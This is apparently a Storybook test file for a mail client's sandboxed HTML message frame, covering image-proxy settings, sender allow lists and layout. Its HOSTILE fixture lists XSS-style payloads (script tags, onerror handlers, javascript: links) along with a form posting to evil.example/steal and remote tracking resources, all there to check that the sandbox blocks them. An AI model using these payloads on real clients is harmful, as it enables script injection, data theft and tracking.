import "@/mail-core/src/mail-workspace.css";
import "@/mail-core/src/mail-list-panel.css";
import type { Meta, StoryObj } from "@storybook/react-vite";
import { expect, screen, userEvent, waitFor, within } from "storybook/test";
import { createMemoryMailImageSenders } from "@/lib/mail/mail-image-senders";
import { MailHtmlFrame } from "@/mail-core/src/mail-html-frame";
import { L } from "./mail-story-shared";

/** Stands in for the image proxy: a data URL, so the story loads nothing from the network. */
const PROXIED_HEADER =
  "data:image/svg+xml," +
  encodeURIComponent(
    '<svg xmlns="http://www.w3.org/2000/svg" width="320" height="120"><rect width="320" height="120" fill="#2f6f4f"/><text x="20" y="70" fill="#fff" font-size="24">Field Notes</text></svg>',
  );
const IMAGES = [{ url: "https://images.fieldnotes.example/header.jpg", proxyUrl: PROXIED_HEADER }];
const SENDER = "editor@fieldnotes.example";

const NEWSLETTER = `
  <h2 style="margin:0 0 8px">Field Notes weekly</h2>
  <img src="https://images.fieldnotes.example/header.jpg" width="320" height="120" alt="Header" style="background:#e8efe9">
  <p>A newsletter with one remote image. <a href="https://fieldnotes.example/issues/42">Read online</a></p>`;

/** Everything a hostile sender might try. None of it may run, load or navigate. */
const HOSTILE = `
  <p id="visible">Hello</p>
  <script>window.__mailPwned = "script"; parent.__mailPwned = "script"</script>
  <img src="x" onerror="window.__mailPwned='onerror'; parent.__mailPwned='onerror'">
  <svg onload="parent.__mailPwned='svg'"></svg>
  <a id="js-link" href="javascript:parent.__mailPwned='link'">Click me</a>
  <form id="form" action="https://evil.example/steal" method="post"><input name="q" value="x"><button id="submit">Send</button></form>
  <meta http-equiv="refresh" content="0;url=https://evil.example/">
  <iframe src="https://evil.example/"></iframe>
  <object data="https://evil.example/x.swf"></object>
  <link rel="stylesheet" href="https://evil.example/track.css">
  <p style="background:url(https://evil.example/pixel.gif)">Tracking pixel in CSS</p>`;

const meta = {
  title: "Features/Mail/Components/HTML frame",
  component: MailHtmlFrame,
  parameters: { layout: "padded" },
  args: {
    html: NEWSLETTER,
    remoteImages: "never",
    L,
    images: IMAGES,
    sender: SENDER,
    // The app fetches allowed images through the proxy; here the stand-in is already local.
    remoteImageUrl: (proxyUrl: string) => Promise.resolve(proxyUrl),
  },
} satisfies Meta<typeof MailHtmlFrame>;

export default meta;

type Story = StoryObj<typeof meta>;

const srcDoc = (canvasElement: HTMLElement) =>
  within(canvasElement).getByTitle("Message content").getAttribute("srcdoc") ?? "";

/** Remote images set to Never: the notice states it, offers nothing and nothing is fetched. */
export const RemoteImagesBlocked: Story = {
  tags: ["vitest-ci"],
  play: async ({ canvasElement }) => {
    const canvas = within(canvasElement);
    await expect(canvas.getByRole("status")).toHaveTextContent(L.remoteImagesBlocked);
    await expect(
      canvas.queryByRole("button", { name: L.loadRemoteImages }),
    ).not.toBeInTheDocument();
    await expect(srcDoc(canvasElement)).not.toContain(PROXIED_HEADER);
  },
};

/** Ask (the default): the banner offers Load images for this message only. */
export const AskBeforeLoading: Story = {
  tags: ["vitest-ci"],
  args: {
    remoteImages: "ask",
    messageId: "story-ask",
    imageSenders: createMemoryMailImageSenders(),
  },
  play: async ({ canvasElement }) => {
    const canvas = within(canvasElement);
    await expect(canvas.getByRole("button", { name: L.remoteImagesOptions })).toBeEnabled();
    await userEvent.click(await canvas.findByRole("button", { name: L.loadRemoteImages }));
    await waitFor(() => expect(canvas.queryByRole("status")).not.toBeInTheDocument());
    // The image now loads from the proxy URL (here a data URL), never from the sender's host.
    await waitFor(() => expect(srcDoc(canvasElement)).toContain(PROXIED_HEADER.slice(0, 40)));
    await expect(srcDoc(canvasElement)).not.toContain("https://images.fieldnotes.example");
  },
};

/** Always from this sender: added to the list, the banner goes and the images load. */
export const AlwaysFromThisSender: Story = {
  tags: ["vitest-ci"],
  args: {
    remoteImages: "ask",
    messageId: "story-always",
    imageSenders: createMemoryMailImageSenders(),
  },
  play: async ({ canvasElement, args }) => {
    const canvas = within(canvasElement);
    await userEvent.click(await canvas.findByRole("button", { name: L.remoteImagesOptions }));
    await userEvent.click(await screen.findByRole("menuitem", { name: L.alwaysFromSender }));
    await waitFor(() => expect(canvas.queryByRole("status")).not.toBeInTheDocument());
    await waitFor(() =>
      expect(args.imageSenders?.getSnapshot().senders.map((s) => s.address)).toEqual([SENDER]),
    );
  },
};

/** A sender already on the list: images load through the proxy without a banner. */
export const SenderOnTheList: Story = {
  tags: ["vitest-ci"],
  args: {
    remoteImages: "ask",
    messageId: "story-listed",
    imageSenders: createMemoryMailImageSenders([SENDER]),
  },
  play: async ({ canvasElement }) => {
    const canvas = within(canvasElement);
    await waitFor(() => expect(canvas.queryByRole("status")).not.toBeInTheDocument());
  },
};

/** The frame is sandboxed without scripts, and hostile markup does nothing. */
export const HostileMarkup: Story = {
  tags: ["vitest-ci"],
  args: { html: HOSTILE, remoteImages: "never" },
  play: async ({ canvasElement }) => {
    const canvas = within(canvasElement);
    const frame = (await canvas.findByTitle("Message content")) as HTMLIFrameElement;
    const sandbox = frame.getAttribute("sandbox") ?? "";
    await expect(sandbox).not.toContain("allow-scripts");
    await expect(sandbox).not.toContain("allow-top-navigation");
    await expect(sandbox).not.toContain("allow-forms");
    await waitFor(() => expect(frame.contentDocument?.getElementById("visible")).toBeTruthy());
    const doc = frame.contentDocument as Document;
    const win = frame.contentWindow as Window & { __mailPwned?: string };
    // Click the javascript: link and the form button; give any handler time to run.
    (doc.getElementById("js-link") as HTMLElement).click();
    (doc.getElementById("submit") as HTMLElement).click();
    await new Promise((resolve) => setTimeout(resolve, 300));
    await expect(win.__mailPwned).toBeUndefined();
    await expect((window as unknown as { __mailPwned?: string }).__mailPwned).toBeUndefined();
    await expect(frame.getAttribute("referrerpolicy")).toBe("no-referrer");
    await expect(frame.getAttribute("srcdoc")).toContain("Content-Security-Policy");
  },
};

/** A newsletter that pins its page to the window (html, body height 100%), as many do. */
const FULL_HEIGHT = `
  <style>html, body { height: 100%; } .page { height: 100%; }</style>
  <table class="page" width="100%" height="100%"><tr><td>
    <h2>Paradox newsletter</h2>
    <div style="height: 900px; background: #f4f1ea">A long issue</div>
    <p id="end">The end of the issue.</p>
  </td></tr></table>`;

/** The frame still grows to the whole message: the sender's 100% height does not pin it. */
export const FullHeightNewsletter: Story = {
  tags: ["vitest-ci"],
  args: { html: FULL_HEIGHT },
  play: async ({ canvasElement }) => {
    const canvas = within(canvasElement);
    const frame = (await canvas.findByTitle("Message content")) as HTMLIFrameElement;
    await waitFor(() => expect(frame.getBoundingClientRect().height).toBeGreaterThan(900));
    const end = frame.contentDocument?.getElementById("end");
    await expect(end).toBeTruthy();
    // The last line lies inside the frame, not cut off below it.
    await expect(end!.getBoundingClientRect().bottom).toBeLessThanOrEqual(
      frame.getBoundingClientRect().height,
    );
  },
};
